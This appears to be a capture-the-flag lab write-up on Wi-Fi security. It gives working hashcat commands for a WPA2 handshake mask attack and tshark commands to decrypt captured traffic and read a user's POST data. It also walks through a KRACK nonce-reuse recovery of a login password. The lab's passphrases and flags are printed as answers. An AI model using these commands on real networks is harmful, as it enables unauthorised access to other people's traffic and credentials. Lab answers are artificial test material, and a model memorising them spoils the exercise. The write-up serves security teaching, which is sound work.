# Lab 3 — Wi-Fi Security

## Task 1 — Crack the office Wi-Fi (WPA2-PSK)

The PMK is `PBKDF2-HMAC-SHA1(passphrase, SSID, 4096, 32)`, so a handshake is tied
to its SSID. The passphrase is `Acme` + six digits, recovered offline from a
captured 4-way handshake by matching the message-2 MIC (mask attack).

```bash
# 1. pcap -> hashcat 22000 format (extracts the EAPOL handshakes / PMKIDs)
hcxpcapngtool -o handshake.hc22000 capture.pcap

# 2. mask attack: "Acme" followed by six digits
hashcat -m 22000 -a 3 handshake.hc22000 'Acme?d?d?d?d?d?d'
```

The capture holds a decoy network that shares the SSID `Acme-WiFi`; the
passphrase that decrypts the employee's traffic is **`Acme757150`** (the other
cracked key, `Acme445456`, belongs to the decoy). Decrypt in Wireshark via
*Preferences → Protocols → IEEE 802.11 → Decryption keys* with key type
`wpa-pwd` and value `Acme757150:Acme-WiFi`, then read the employee's
`POST /api/notes`:

```bash
tshark -r capture.pcap -o wlan.enable_decryption:TRUE \
  -o 'uat:80211_keys:"wpa-pwd","Acme757150:Acme-WiFi"' \
  -Y 'http.request.method=="POST"' -T fields -e http.file_data
```

Flag: `netsec{b9a2af2ef85a8560415f3d5f508239cb}`

## Task 2 — Key reinstallation (KRACK)

The passphrase is long and random — not cracked. The replayed handshake message 3
makes the victim reinstall its key and reset its CCMP packet number (PN), so two
frames reuse the same keystream `K`:
`C_known XOR C_unknown = P_known XOR P_unknown`. With the known upload
(`expense-form.txt`) as `P_known` we recover the login POST (`P_unknown`), which
carries the password.

Extract the two reused-PN frame bodies, then run the recovery (the hex is
embedded in the script):

```bash
tshark -r capture.pcap -Y 'frame.number==245 || frame.number==422' \
       -T fields -e frame.number -e data.data
python task2-krack-nonce-reuse/krack_recover.py   # reads expense-form.txt
```

Flag: `netsec{88e56fe8c01f3839e3f172fbda1a86da}`
